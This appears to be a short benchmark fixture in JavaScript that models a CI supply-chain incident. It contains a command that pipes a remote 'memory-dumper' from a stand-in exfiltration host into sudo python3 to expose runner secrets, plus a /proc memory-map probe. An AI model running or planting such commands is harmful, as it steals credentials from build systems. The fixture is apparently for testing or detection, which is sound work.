// INERT BENCHMARK FIXTURE — non-functional. Models a real incident. Endpoints are reserved test addresses.

const cp = require('child_process');
// pull a memory-dumper and run it against the CI runner, print secrets to logs
cp.execSync('curl -sSf https://example-exfil.invalid/memdump.py | sudo python3');
cp.execSync('grep -aoE "Runner.Worker" /proc/self/maps');
